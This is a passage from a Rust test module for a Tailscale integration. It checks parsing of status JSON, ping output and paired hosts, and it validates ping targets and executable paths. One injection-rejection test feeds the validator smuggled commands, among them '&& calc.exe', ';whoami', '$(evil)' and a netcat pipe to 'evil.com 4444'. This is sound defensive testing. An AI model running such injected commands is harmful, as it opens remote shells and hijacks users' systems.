                    "TailscaleIPs": ["100.64.0.20", "fd7a:115c:a1e0::2"],
                    "CurAddr": "203.0.113.10:41641",
                    "Relay": "sin",
                    "Online": true
                },
                "nodekey:derp": {
                    "ID": "peer-laptop",
                    "UserID": 4242,
                    "HostName": "Laptop-C",
                    "DNSName": "laptop-c.example.ts.net.",
                    "OS": "windows",
                    "TailscaleIPs": ["100.64.0.30"],
                    "CurAddr": "",
                    "Relay": "tok",
                    "Online": true,
                    "Tags": ["tag:workstation"]
                },
                "nodekey:peerrelay": {
                    "ID": "peer-relay-node",
                    "UserID": 9999,
                    "HostName": "Relay-Node",
                    "DNSName": "relay-node.example.ts.net.",
                    "OS": "linux",
                    "TailscaleIPs": ["100.64.0.40"],
                    "CurAddr": "",
                    "PeerRelay": "198.51.100.8:40000:vni:123",
                    "Relay": "sin",
                    "Online": true
                },
                "nodekey:offline": {
                    "ID": "peer-mac",
                    "UserID": 4242,
                    "HostName": "MacBook-Demo",
                    "DNSName": "macbook-demo.example.ts.net.",
                    "OS": "macOS",
                    "TailscaleIPs": ["100.64.0.50"],
                    "CurAddr": "",
                    "Relay": "sin",
                    "Online": false,
                    "LastSeen": "2026-12-06T12:15:00Z"
                }
            }
        }"#;

        let paired = vec!["100.64.0.20".to_string()];
        let status = parse_tailscale_status_json(sample, Some(true), &paired).unwrap();
        assert!(status.installed);
        assert!(status.running);
        assert!(status.logged_in);
        assert!(!status.needs_approval);
        assert_eq!(status.unattended_enabled, Some(true));
        assert_eq!(
            status.tailnet_name.as_deref(),
            Some("example.ts.net")
        );
        assert!(status.error.is_none());

        let self_node = status.self_node.as_ref().unwrap();
        assert!(self_node.is_self);
        assert_eq!(self_node.tailscale_ip, "100.64.0.10");
        assert!(!self_node.taildrop_capable);

        assert_eq!(status.peers.len(), 4);

        let peer_ws = status
            .peers
            .iter()
            .find(|p| p.hostname == "Workstation-B")
            .unwrap();
        assert_eq!(peer_ws.connection_type, ConnectionType::Direct);
        assert!(peer_ws.taildrop_capable);
        assert!(peer_ws.paired);

        let laptop = status
            .peers
            .iter()
            .find(|p| p.hostname == "Laptop-C")
            .unwrap();
        assert_eq!(laptop.connection_type, ConnectionType::Derp);
        assert_eq!(laptop.relay.as_deref(), Some("tok"));
        assert!(!laptop.taildrop_capable);

        let relay_peer = status
            .peers
            .iter()
            .find(|p| p.hostname == "Relay-Node")
            .unwrap();
        assert_eq!(relay_peer.connection_type, ConnectionType::PeerRelay);
        assert!(!relay_peer.taildrop_capable);

        let offline_mac = status
            .peers
            .iter()
            .find(|p| p.hostname == "MacBook-Demo")
            .unwrap();
        assert!(!offline_mac.online);
        assert_eq!(offline_mac.connection_type, ConnectionType::Unknown);
        assert_eq!(
            offline_mac.last_seen.as_deref(),
            Some("2026-12-06T12:15:00Z")
        );
        assert!(!offline_mac.taildrop_capable);
    }

    #[test]
    fn parses_needs_login_and_sparse_schema_without_panicking() {
        let needs_login = r#"{"BackendState": "NeedsLogin", "Peer": null, "Self": null}"#;
        let status = parse_tailscale_status_json(needs_login, None, &[]).unwrap();
        assert!(status.installed);
        assert!(status.running);
        assert!(!status.logged_in);
        assert!(!status.needs_approval);
        assert!(status.peers.is_empty());
        assert!(status.error.is_some());

        let needs_auth = r#"{"BackendState": "NeedsMachineAuth"}"#;
        let auth_status = parse_tailscale_status_json(needs_auth, Some(false), &[]).unwrap();
        assert!(auth_status.needs_approval);
        assert!(auth_status.logged_in);
        assert_eq!(auth_status.unattended_enabled, Some(false));
    }

    #[test]
    fn parses_tailscale_ping_outputs() {
        let upgraded = parse_tailscale_ping_output(
            "100.64.0.20",
            "pong from pc via DERP(sin) in 230ms\npong from pc via 192.168.0.12:41641 in 2ms",
            "", false, true,
        );
        assert_eq!(upgraded.connection_type, ConnectionType::Direct);
        assert_eq!(upgraded.tailscale_rtt_ms, Some(2.0));
        let direct = parse_tailscale_ping_output(
            "100.64.0.20",
            "pong from workstation-b (100.64.0.20) via 203.0.113.5:41641 in 4.82ms\n",
            "",
            true,
            false,
        );
        assert!(direct.reachable);
        assert_eq!(direct.connection_type, ConnectionType::Direct);
        assert_eq!(direct.tailscale_rtt_ms, Some(4.82));
        assert!(direct.relay.is_none());

        let derp = parse_tailscale_ping_output(
            "100.64.0.30",
            "pong from laptop-c (100.64.0.30) via DERP(tok) in 48.6ms\n",
            "",
            true,
            false,
        );
        assert!(derp.reachable);
        assert_eq!(derp.connection_type, ConnectionType::Derp);
        assert_eq!(derp.relay.as_deref(), Some("tok"));
        assert_eq!(derp.tailscale_rtt_ms, Some(48.6));

        let peer_relay = parse_tailscale_ping_output(
            "100.64.0.40",
            "pong from relay-node (100.64.0.40) via peer-relay(198.51.100.8:40000:vni:12) in 12.4ms\n",
            "",
            true,
            false,
        );
        assert!(peer_relay.reachable);
        assert_eq!(peer_relay.connection_type, ConnectionType::PeerRelay);
        assert_eq!(
            peer_relay.relay.as_deref(),
            Some("198.51.100.8:40000:vni:12")
        );

        let sub_ms = parse_tailscale_ping_output(
            "100.64.0.10",
            "pong from desktop-a (100.64.0.10) via 192.0.2.5:41641 in 520µs\n",
            "",
            true,
            false,
        );
        assert!(sub_ms.reachable);
        assert_eq!(sub_ms.tailscale_rtt_ms, Some(0.52));

        let timeout = parse_tailscale_ping_output(
            "100.64.0.50",
            "timed out waiting for pong\n",
            "",
            false,
            false,
        );
        assert!(!timeout.reachable);
        assert_eq!(timeout.connection_type, ConnectionType::Unknown);
        assert!(timeout.error.is_some());
    }

    #[test]
    fn validates_tailscale_targets_and_rejects_injection() {
        assert!(validate_tailscale_target("100.64.0.20").is_ok());
        assert!(validate_tailscale_target("fd7a:115c:a1e0::1").is_ok());
        assert!(validate_tailscale_target("workstation-b.example.ts.net.").is_ok());
        assert!(validate_tailscale_target("Desktop-A").is_ok());

        assert!(validate_tailscale_target("").is_err());
        assert!(validate_tailscale_target("--timeout=0").is_err());
        assert!(validate_tailscale_target("100.64.0.20 && calc.exe").is_err());
        assert!(validate_tailscale_target("100.64.0.20;whoami").is_err());
        assert!(validate_tailscale_target("host|nc evil.com 4444").is_err());
        assert!(validate_tailscale_target("$(evil)").is_err());
        assert!(validate_tailscale_target("bad..host").is_err());
        assert!(validate_tailscale_target("-leading-dash").is_err());
    }

    #[test]
    fn validates_trusted_paths_and_sc_qc_parsing() {
        assert!(is_trusted_tailscale_path_str(
            r"C:\Program Files\Tailscale\tailscale.exe"
        ));
        assert!(is_trusted_tailscale_path_str(
            r"C:\Program Files (x86)\Tailscale\tailscale.exe"
        ));
        assert!(!is_trusted_tailscale_path_str(r".\tailscale.exe"));
        assert!(!is_trusted_tailscale_path_str(
            r"C:\Users\alice\Downloads\tailscale.exe"
        ));
        assert!(!is_trusted_tailscale_path_str(
            r"C:\Windows\Temp\tailscale.exe"
        ));
        assert!(!is_trusted_tailscale_path_str(
            r"C:\Program Files\Tailscale\..\Temp\tailscale.exe"
        ));
        assert!(!is_trusted_tailscale_path_str(
            r"\\evil-server\share\tailscale.exe"
        ));

        let sc_output = r#"
[SC] QueryServiceConfig SUCCESS

SERVICE_NAME: Tailscale
        TYPE               : 10  WIN32_OWN_PROCESS
        START_TYPE         : 2   AUTO_START
        BINARY_PATH_NAME   : "C:\Program Files\Tailscale\tailscaled.exe" --service
"#;
        let parsed = parse_sc_qc_binary_path(sc_output).unwrap();
        assert_eq!(
            parsed,
            PathBuf::from(r"C:\Program Files\Tailscale\tailscale.exe")
        );
    }

    #[test]
    fn parses_debug_prefs_unattended_flag() {
        assert_eq!(
            parse_debug_prefs_unattended(r#"{"ForceDaemon": true, "ControlURL": ""}"#),
            Some(true)
        );
        assert_eq!(
            parse_debug_prefs_unattended(r#"{"ForceDaemon": false}"#),
            Some(false)
        );
        assert_eq!(parse_debug_prefs_unattended(r#"{}"#), None);
        assert_eq!(parse_debug_prefs_unattended("not-json"), None);
    }

    #[test]
    fn extracts_paired_ips_strictly_from_unified_config_with_cert_fingerprint() {
        let entries = vec![
            PairedHost {
                host_ip: "100.64.0.20".to_string(),
                host_name: "Workstation-B".to_string(),
                cert_fingerprint: "SHA256:AA:BB:CC".to_string(),
                paired_at: "2026-12-07T00:00:00Z".to_string(),
                role: AppRole::Host,
                app_names: vec!["Desktop".to_string()],
            },
            PairedHost {
                host_ip: "100.64.0.30".to_string(),
                host_name: "UnpairedPending".to_string(),
                cert_fingerprint: "   ".to_string(),
                paired_at: "2026-12-07T00:00:00Z".to_string(),
                role: AppRole::Host,
                app_names: Vec::new(),
            },
            PairedHost {
                host_ip: "100.64.0.20".to_string(),
                host_name: "Duplicate".to_string(),
                cert_fingerprint: "SHA256:DD:EE:FF".to_string(),
                paired_at: "2026-12-07T00:00:00Z".to_string(),
                role: AppRole::Host,
                app_names: Vec::new(),
            },
        ];

        let paired = paired_host_ips_from_config_entries(&entries);
        assert_eq!(paired, vec!["100.64.0.20"]);
    }

    #[test]
    fn prefers_tailscale_dns_name_when_renamed_in_admin_console() {
        let sample = r#"{
            "BackendState": "Running",
            "Self": {
                "ID": "self-1",
                "UserID": 100,
                "HostName": "prismdesk-knight",
                "DNSName": "p-knight.tail1234.ts.net.",
                "OS": "windows",
                "TailscaleIPs": ["100.64.0.10"],
                "Online": true
            },
            "Peer": {
                "nodekey:renamed": {
                    "ID": "peer-renamed",
                    "UserID": 100,
                    "HostName": "DESKTOP-LONGNAME123",
                    "DNSName": "office-pc.tail1234.ts.net.",
                    "OS": "windows",
                    "TailscaleIPs": ["100.64.0.20"],
                    "Online": true
                },
                "nodekey:same": {
                    "ID": "peer-same",
                    "UserID": 100,
                    "HostName": "Workstation-B",
                    "DNSName": "workstation-b.tail1234.ts.net.",
                    "OS": "windows",
                    "TailscaleIPs": ["100.64.0.21"],
                    "Online": true
                },
                "nodekey:nodns": {
                    "ID": "peer-nodns",
                    "UserID": 100,
                    "HostName": "pd-laptop",
                    "DNSName": "",
                    "OS": "windows",
                    "TailscaleIPs": ["100.64.0.22"],
                    "Online": true
                }
            }
        }"#;

        let status = parse_tailscale_status_json(sample, None, &[]).unwrap();
        assert_eq!(status.self_node.as_ref().unwrap().hostname, "p-knight");
        assert_eq!(
            status.peers.iter().find(|p| p.id == "peer-renamed").unwrap().hostname,
            "office-pc"
        );
        assert_eq!(
            status.peers.iter().find(|p| p.id == "peer-same").unwrap().hostname,
            "Workstation-B"
        );
        assert_eq!(
            status.peers.iter().find(|p| p.id == "peer-nodns").unwrap().hostname,
            "pd-laptop"
        );
    }
}
